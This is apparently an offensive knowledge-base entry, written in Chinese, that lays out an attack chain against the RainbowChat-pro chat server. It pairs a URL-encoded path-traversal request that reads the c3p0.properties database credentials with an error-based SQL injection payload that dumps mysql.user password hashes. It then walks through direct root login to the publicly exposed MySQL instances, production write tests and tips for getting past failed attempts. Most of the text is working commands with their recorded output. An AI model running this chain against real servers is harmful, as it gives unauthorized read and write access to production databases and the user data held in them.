# 应用配置泄露 MySQL 明文口令 + 同主机 MySQL 公网暴露 → 直连生产库读写

> 适用面：Java/Tomcat 系应用（本例 RainbowChat `rainbowchat-pro`，c3p0 连接池），存在未授权任意文件读取，
> 且同一主机的 MySQL 端口对公网开放、账号为 `'root'@'%'`。
> 整条链零账号、零交互；核心价值是把「SQL 注入逐字符抽库」升级为「拿配置文件里的明文口令直连写库」。
> 关联条目：KB 1344（ShortVideoDownloader 任意文件读取）、KB 1303（rest_post 1016/25/7 报错注入）。

## 0. 前置条件（缺一条就是假阴性，不要急着判死）

1. 目标存在未授权任意文件读取，且能读到应用的 classpath 配置（本例 `WEB-INF/classes/c3p0.properties`）；
2. 同主机至少一个 MySQL 端口公网可达（本例 3309 / 3316；同主机 3306 是另一个实例）；
3. 账号授权含外网主机（`root@%`），口令未轮换。

## 1. 取 JDBC 配置 —— 拿到明文口令（只读）

```
curl -sSk --noproxy '*' -D- \
  "https://<IM_HOST>/rainbowchat-pro/ShortVideoDownloader?user_uid=1&file_name=t.mp4&file_md5=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fusr%2flocal%2ftomcat%2fwebapps%2frainbowchat-pro%2fWEB-INF%2fclasses%2fc3p0.properties"
```

实测回显（HTTP 200，Content-Length: 2363）：

```
c3p0.user=root
c3p0.password=<REDACTED>
c3p0.jdbcUrl=jdbc:mysql://mysql:3306/chat_pro?...
```

要点：
- `file_md5` 里的 `../` 与 `/` 必须 URL 编码（`%2e%2e%2f`、`%2f`）；literal `../` 在本端点常触发
  `curl: (35) ... unexpected eof`（传输层重置），不是漏洞不存在。
- 该端点不做 toLowerCase，`WEB-INF` 大写段可读（相对 `BigFileDownloader` 的能力增量，见 KB 1344）。
- 判据是「200 + Content-Length>0 + 内容可读」；未命中同样是 200，但 `Content-Length: 0`。
- 备选文件名：`c3p0.properties`、`jdbc.properties`、`db.properties`、`application.properties`。
- 正控：先读 `etc/hostname`（应 200/13B 左右），确认读取器活着再谈配置文名。

## 2. 交叉验证「这就是生产库口令」（可选，但定级最有力）

同站未授权 SQL 注入（`POST /rainbowchat-pro/rest_post`）读 `mysql.user`：

```json
{"processorId":1016,"jobDispatchId":25,"actionId":7,
 "newData":"extractvalue(1,concat(0x7e,(select authentication_string from mysql.user where user='root' limit 1)))",
 "oldData":""}
```

回显形如 `...XPATH syntax error: '~chat_pro'`（同一注入点换子查询即取哈希）。

比对方式：
- `authentication_string` 以 `*` 开头 → `mysql_native_password`，本地算 `SHA1(SHA1(口令))`（大写 hex 前加 `*`）逐字节比对；
- 以 `$A$` 开头 → `caching_sha2_password`，无法离线复算，直接做第 3 步。

命中即同时证明两件事：配置文件里的口令 = 数据库真实身份；库名与第 1 步 `jdbcUrl` 一致。

## 3. 直连暴露的 MySQL（口令不落 ps/history）

```
printf '[client]\nuser=root\npassword=<口令>\n' > .my.cnf && chmod 600 .my.cnf

mysql --defaults-extra-file=.my.cnf -h <DB_HOST> -P <PORT> --connect-timeout=8 \
      -e "select version(),current_user(),@@hostname;"

mysql --defaults-extra-file=.my.cnf -h <DB_HOST> -P <PORT> \
      -e "show grants; show databases;"
```

实测回显：

```
8.3.0    root@%
GRANT ALL PRIVILEGES ON *.* TO `root`@`%` WITH GRANT OPTION
（含 SELECT/INSERT/UPDATE/DELETE/CREATE/DROP/FILE/SUPER）
```

## 4. 生产库读写取证（先建自己的证明表，绝不改业务表，做完清场）

```
use chat_pro;

create table if not exists zz_proof_<id>(
  id int primary key, note varchar(64), created_at datetime);
insert into zz_proof_<id> values(1,'written_by_<id>',now());
select * from zz_proof_<id>;
update zz_proof_<id> set note='update_verified' where id=1;
select * from zz_proof_<id>;

-- 取证完成
drop table zz_proof_<id>;
```

实测结果：`Query OK, 1 row affected`，回读 `1 | written_by_task292_root@% | 2026-11-12 00:38:51`，
update 后回读 `1 | update_verified | ...`。业务表现场 59 张表未改动。

## 5. 横行与实例区分（易踩坑）

同一台主机常并存多个 MySQL 实例：

| 端口 | 版本 | 结果 |
|---|---|---|
| 3306 | 8.0.36 | 拒绝该口令（**另一实例，不能据此判死**） |
| 3309 | 8.3.0 | 该口令登录成功，`root@%`，`chat_pro` 库 |
| 3316 | 8.3.0 | 同口令也可登录（`supply_chain` 库） |

做法：对每个开放端口各连一次，登录后 `select database(); show databases;` 区分实例与库；
可以 3306 打 greeting 拿版本（KB 1299）做指纹，但不要用 3306 的认证结果代表 3309。

## 6. 常见失败原因

- `200 / Content-Length: 0`：路径层数或文件名不对（容器化 Tomcat 里部分配置在 jar 内，结构性读不到，见 KB 1347）。
- `curl: (35) unexpected eof`：query 里的 `../` 没编码。
- `ERROR 1045 Access denied`：口令已轮换，或账号 host 限定 → 回第 2 步走注入通道。
- `Host '<ip>' is not allowed to connect`：MySQL IP 白名单，换出口或走内网。
- `ERROR 2003`：端口不通/被 DROP，与「服务在但拒绝认证」是两回事，分层判。